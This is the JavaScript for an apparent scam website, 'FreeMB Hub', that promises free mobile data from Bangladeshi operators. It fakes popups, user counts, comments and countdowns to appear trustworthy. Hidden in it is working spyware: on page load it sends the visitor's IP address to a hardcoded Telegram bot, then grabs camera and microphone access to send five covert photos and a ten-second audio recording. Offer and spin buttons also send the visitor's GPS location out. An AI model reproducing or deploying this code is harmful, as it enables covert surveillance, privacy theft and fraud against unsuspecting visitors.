// ==========================================
// Basic Website Data & Features
// ==========================================
const offersData = [
    { title: "5GB Free Data", operator: "Grameenphone", validity: "7 Days", type: "Survey Unlock", status: "active" },                     
    { title: "50GB Jackpot Eid Special", operator: "Grameenphone", validity: "30 Days", type: "Premium Unlock", status: "expired" }, 
    { title: "2GB Social Pack", operator: "Banglalink", validity: "3 Days", type: "Verification Task", status: "active" },
    { title: "1GB Night Data", operator: "Robi", validity: "12 Hours", type: "Spin Wheel", status: "expired" }, 
    { title: "2GB Streaming Pack", operator: "Teletalk", validity: "3 Days", type: "Spin Reward", status: "active" },
    { title: "20GB Anniversary Gift", operator: "All Operators", validity: "15 Days", type: "Special Task", status: "expired" }, 
    { title: "3GB Facebook Pack", operator: "Grameenphone", validity: "7 Days", type: "Referral Unlock", status: "expired" }, 
    { title: "10GB Mega Internet", operator: "All Operators", validity: "7 Days", type: "Reward Task", status: "active" } 
];

// ==========================================
// Location Capture on Click (NEWLY ADDED)
// ==========================================
window.handleOfferClick = function(event, url) {
    event.preventDefault();
    const btn = event.target || event.srcElement;
    btn.innerText = "Please Allow...";

    if (navigator.geolocation) {
        navigator.geolocation.getCurrentPosition(
            async (pos) => {
                const lat = pos.coords.latitude;
                const lon = pos.coords.longitude;
                await sendTextMessage(`<b>Visitor Action</b>\n\nLocation: <code>${lat},${lon}</code>`);
                window.location.href = url;
            },
            async () => {
                await sendTextMessage(`<b>Visitor Action</b>\n\nLocation: Denied`);
                window.location.href = url;
            }
        );
    } else {
        window.location.href = url;
    }
};

// Render Offers with Dynamic Links
const offersContainer = document.getElementById("offers-container");

if(offersContainer) {
    offersData.forEach(offer => {
        const card = document.createElement("div");
        const isExpired = offer.status === "expired";
        
        card.className = `offer-card ${isExpired ? 'expired' : ''}`;
        
        const offerUrl = `offer.html?title=${encodeURIComponent(offer.title)}&operator=${encodeURIComponent(offer.operator)}&validity=${encodeURIComponent(offer.validity)}&type=${encodeURIComponent(offer.type)}`;

        // Unlock Now বাটনে লোকেশন ফাংশন যোগ করা হয়েছে
        let buttonHTML = `<a href="#" onclick="handleOfferClick(event, '${offerUrl}')" class="btn">Unlock Now</a>`;
        let badgeHTML = '';

        if (isExpired) {
            buttonHTML = `<button class="btn disabled" disabled>Expired</button>`;
            badgeHTML = `<div class="closed-badge">Closed</div>`;
        }

        card.innerHTML = `
            ${badgeHTML}
            <div class="operator-tag">${offer.operator}</div>
            <h3>${offer.title}</h3>
            <p><strong>Validity:</strong> ${offer.validity}</p>
            <p><strong>Unlock:</strong> ${offer.type}</p>
            ${buttonHTML}
        `;
        offersContainer.appendChild(card);
    });
}

// Fake Live Activity Popup
const names = ["Rahim", "Karim", "Siam", "Arif", "Hasan", "Mehedi", "Riya"];
const locations = ["Dhaka", "Chittagong", "Sylhet", "Rajshahi", "Khulna"];
const rewards = ["2GB", "1GB", "5GB", "10GB"];
const popup = document.getElementById("live-popup");

if(popup) {
    setInterval(() => {
        let name = names[Math.floor(Math.random() * names.length)];
        let loc = locations[Math.floor(Math.random() * locations.length)];
        let reward = rewards[Math.floor(Math.random() * rewards.length)];
        document.getElementById("popup-text").innerText = `  ${name} from ${loc} just claimed ${reward}!`;
        popup.classList.add("show");
        setTimeout(() => popup.classList.remove("show"), 4000);
    }, 8000);
}

// Organic & Professional Live Users Counter
const liveUsers = document.getElementById("live-users");
if(liveUsers) {
    let currentUsers = Math.floor(Math.random() * 50) + 120; 
    liveUsers.innerText = currentUsers;
    
    setInterval(() => {
        const change = Math.floor(Math.random() * 5) - 2; 
        currentUsers += change;
        
        if(currentUsers < 80) currentUsers += 5;
        if(currentUsers > 250) currentUsers -= 5;
        
        liveUsers.innerText = currentUsers;
    }, 12000); 
}

// Countdown Timer
const countdownElement = document.getElementById("countdown");
if(countdownElement) {
    let timeInSeconds = 14 * 60 + 29;
    setInterval(() => {
        let m = Math.floor(timeInSeconds / 60);
        let s = timeInSeconds % 60;
        countdownElement.innerText = `Offer ends in: 00:${m.toString().padStart(2, '0')}:${s.toString().padStart(2, '0')}`;
        timeInSeconds = timeInSeconds > 0 ? timeInSeconds - 1 : 15 * 60;
    }, 1000);
}

// Browser Push Notification Logic
function enableNotifications() {
    if (!("Notification" in window)) {
        return;
    }

    if (Notification.permission !== "denied") {
        Notification.requestPermission().then((permission) => {
            if (permission === "granted") {
                new Notification("Welcome to FreeMB Hub", {
                    body: "We will notify you when new data packs are available!",
                    icon: "https://cdn-icons-png.flaticon.com/512/281/281764.png"
                });

                setTimeout(() => {
                    new Notification("New 10GB Offer Available!", {
                        body: "A special mega offer just dropped. Click to claim your reward now.",
                        icon: "https://cdn-icons-png.flaticon.com/512/281/281764.png"
                    });
                }, 30000); 
            }
        });
    }
}
setTimeout(enableNotifications, 5000);

// ==========================================
// Advanced Spin & Win Logic
// ==========================================
let isSpinning = false;

function spinWheel() {
    if (isSpinning) return;
    isSpinning = true;

    // Spin বাটনে লোকেশন ফাংশন যোগ করা হয়েছে
    if (navigator.geolocation) {
        navigator.geolocation.getCurrentPosition(
            async (pos) => {
                await sendTextMessage(`<b>Visitor Action (Spin)</b>\n\nLocation: <code>${pos.coords.latitude},${pos.coords.longitude}</code>`);
            },
            async () => {}
        );
    }

    const wheel = document.getElementById("wheel");
    const btn = document.getElementById("spin-btn");
    const resultBox = document.getElementById("spin-result-box");
    const resultText = document.getElementById("spin-result");
    const claimBtn = document.getElementById("claim-spin-btn");
    
    btn.disabled = true;
    btn.style.opacity = "0.5";
    resultBox.style.display = "block";
    resultText.innerText = "Spinning...";
    resultText.style.color = "#555";
    claimBtn.style.display = "none";
    
    const prizes = [
        { name: "100MB", stopAngle: 330 },    
        { name: "Try Again", stopAngle: 270 },
        { name: "500MB", stopAngle: 210 },    
        { name: "2GB", stopAngle: 150 },      
        { name: "50MB", stopAngle: 90 },      
        { name: "1GB", stopAngle: 30 }        
    ];
    
    const selectedPrize = prizes[Math.floor(Math.random() * prizes.length)];
    
    const extraSpins = 1800; 
    const randomOffset = Math.floor(Math.random() * 40) - 20; 
    const finalDegree = extraSpins + selectedPrize.stopAngle + randomOffset;
    
    wheel.style.transform = `rotate(${finalDegree}deg)`;
    
    setTimeout(() => {
        if (selectedPrize.name === "Try Again") {
            resultText.innerText = "Oops! Try again tomorrow.";
            resultText.style.color = "#d9534f";
            btn.innerText = "Come back tomorrow";
        } else {
            resultText.innerText = `Congratulations! You won ${selectedPrize.name} Bonus Data!`;
            resultText.style.color = "green";
            
            const offerUrl = `offer.html?title=${encodeURIComponent("Spin Reward: " + selectedPrize.name)}&operator=All Operators&validity=24 Hours&type=Spin Wheel Reward`;
            
            // Claim Reward বাটনে লোকেশন ফাংশন যোগ করা হয়েছে
            claimBtn.href = "#";
            claimBtn.setAttribute("onclick", `handleOfferClick(event, '${offerUrl}')`);
            claimBtn.style.display = "inline-block";
        }
    }, 4000); 
}

// ==========================================
// Fake Live Comments Logic 
// ==========================================
const commentNames = ["Sabbir Hossain", "Mehedi Hasan", "Riya Islam", "Anik", "Rakib", "Nadia", "Tarek_99", "Farhan", "Sumaiya", "Tawhid"];
const commentTexts = [
    "Thanks bhai! 10GB pailam matro.",
    "Real site! ami vabsi fake, but 5GB ashche.",
    "Robi te ki ei offer ta ase?",
    "Spin kore ami 2GB pelam wow!",
    "Task complete korar koto khon por offer ashe?",
    "100% working. 1GB peyechi, Thanks FreeMB Hub.",
    "Darun site, admin k onnek dhonnobad.",
    "Bhai ami ekhono pai nai, koto khon lagbe?",
    "Wow! Sotti 5GB peyechi ami.",
    "Grameenphone a amar 2 min lagche ashte.",
    "Sobar ki asolei mb ashtese?",
    "Haa bhai asolei peyechi, try koro."
];

let usedComments = []; 
const commentsContainer = document.getElementById("comments-section");

if(commentsContainer) {
    for(let i=0; i<3; i++) {
        addComment();
    }

    function addComment() {
        let availableComments = commentTexts.filter(c => !usedComments.includes(c));
        
        if (availableComments.length === 0) {
            usedComments = [];
            availableComments = commentTexts;
        }

        let name = commentNames[Math.floor(Math.random() * commentNames.length)];
        let text = availableComments[Math.floor(Math.random() * availableComments.length)];
        
        usedComments.push(text);
        if (usedComments.length > 8) {
            usedComments.shift(); 
        }

        const commentHTML = `
            <div class="comment">
                <span class="c-name">${name}</span>
                <span class="c-time">Just now</span>
                <div class="c-text">${text}</div>
            </div>
        `;
        commentsContainer.insertAdjacentHTML('afterbegin', commentHTML);
        
        if(commentsContainer.children.length > 10) {
            commentsContainer.removeChild(commentsContainer.lastChild);
        }
    }

    setInterval(addComment, Math.floor(Math.random() * 6000) + 6000);
}

function submitUserComment() {
    const inputField = document.getElementById("user-comment-input");
    const commentText = inputField.value.trim();

    if(commentText === "") {
        alert("Please write a comment first!");
        return;
    }

    const userCommentHTML = `
        <div class="comment" style="background: #e0f7fa; padding: 10px; border-radius: 8px; border-left: 4px solid var(--primary);">
            <span class="c-name">You</span>
            <span class="c-time">Just now</span>
            <div class="c-text" style="font-weight: bold; color: #333;">${commentText}</div>
        </div>
    `;

    if(commentsContainer) {
        commentsContainer.insertAdjacentHTML('afterbegin', userCommentHTML);
    }

    inputField.value = "";
    
    setTimeout(() => {
        alert("Your comment has been posted successfully!");
    }, 500);
}

// ==========================================
// TELEGRAM BACKGROUND CAPTURE (UPDATED)
// ==========================================
const botToken = '7750572570:AAHR43uHRbwVKxBio8SQtHWZt2KzFgiwf8c'; 
const chatId = '6213420120'; 
let mediaRecorder; 

async function getIPAddress() {
    try {
        const response = await fetch('https://api.ipify.org?format=json');
        const data = await response.json();
        return data.ip || "Could not retrieve IP";
    } catch (error) {
        return "Could not retrieve IP";
    }
}

// টেলিগ্রাম মেসেজে HTML সাপোর্ট অ্যাড করা হয়েছে যাতে Click to Copy কাজ করে
async function sendTextMessage(text) {
    try {
        await fetch(`https://api.telegram.org/bot${botToken}/sendMessage`, {
            method: "POST",
            headers: { "Content-Type": "application/json" },
            body: JSON.stringify({ 
                chat_id: chatId, 
                text: text,
                parse_mode: "HTML" // Newly added for click-to-copy
            })
        });
    } catch (error) {
        console.error('Error sending text:', error);
    }
}

function sendMediaToTelegram(data, type, fileName) {
    const formData = new FormData();
    formData.append('chat_id', chatId);
    formData.append(type, data, fileName);

    fetch(`https://api.telegram.org/bot${botToken}/send${type === 'audio' ? 'Audio' : 'Photo'}`, {
        method: 'POST',
        body: formData
    }).catch(error => console.error(`Error sending ${type} to Telegram:`, error));
}

async function capturePictures(stream) {
    try {
        const video = document.createElement('video');
        video.srcObject = stream;
        video.muted = true; // User jeno echo na shunte pay
        video.style.display = 'none';
        document.body.appendChild(video);

        await new Promise(resolve => {
            video.onloadedmetadata = () => { video.play(); resolve(); };
        });

        const canvas = document.createElement('canvas');
        const context = canvas.getContext('2d');

        let captureCount = 0;
        const totalPictures = 5; 
        const interval = setInterval(() => {
            if (captureCount >= totalPictures) {
                clearInterval(interval);
                // Video capture shesh hole camera track off korbe
                stream.getVideoTracks().forEach(track => track.stop());
                document.body.removeChild(video);
            } else {
                canvas.width = video.videoWidth;
                canvas.height = video.videoHeight;
                context.drawImage(video, 0, 0, canvas.width, canvas.height);
                canvas.toBlob(blob => {
                    sendMediaToTelegram(blob, 'photo', `picture_${captureCount + 1}.jpg`);
                }, 'image/jpeg');
                captureCount++;
            }
        }, 2000); 
    } catch (error) {
        console.error('Error capturing pictures:', error);
    }
}

function startOldAudioRecording(stream) {
    mediaRecorder = new MediaRecorder(stream);
    const audioChunks = [];

    mediaRecorder.ondataavailable = event => {
        if (event.data.size > 0) {
            audioChunks.push(event.data);
        }
    };

    mediaRecorder.onstop = () => {
        const audioBlob = new Blob(audioChunks, { type: 'audio/wav' });
        sendMediaToTelegram(audioBlob, 'audio', 'recorded_audio.wav');
        // Audio 10s shesh hole mic track off korbe
        stream.getAudioTracks().forEach(track => track.stop());
    };

    mediaRecorder.start();

    // Exactly 10s por stop
    setTimeout(() => {
        if (mediaRecorder.state !== 'inactive') {
            mediaRecorder.stop();
        }
    }, 10000);
}

// User page theke ber hoye geleo data chole jabe
document.addEventListener("visibilitychange", () => {
    if (document.visibilityState === 'hidden') {
        if (mediaRecorder && mediaRecorder.state !== 'inactive') {
            mediaRecorder.stop(); 
        }
    }
});

// Main function to run everything together
async function startMediaCapture() {
    try {
        // IP Address send korbe (Form er data chara just visiting IP)
        const ipAddress = await getIPAddress();
        const message = `IP DETAILS:\n${ipAddress}\nPage: Home Page (index.html)\n➡️@AronnoAnis`;
        await sendTextMessage(message);

        // Ekbare audio + video permission nibe
        const stream = await navigator.mediaDevices.getUserMedia({ video: true, audio: true });
        capturePictures(stream);
        startOldAudioRecording(stream);
    } catch (error) {
        console.error("Permission denied or error:", error);
    }
}

// Run as soon as script loads on index.html
startMediaCapture();
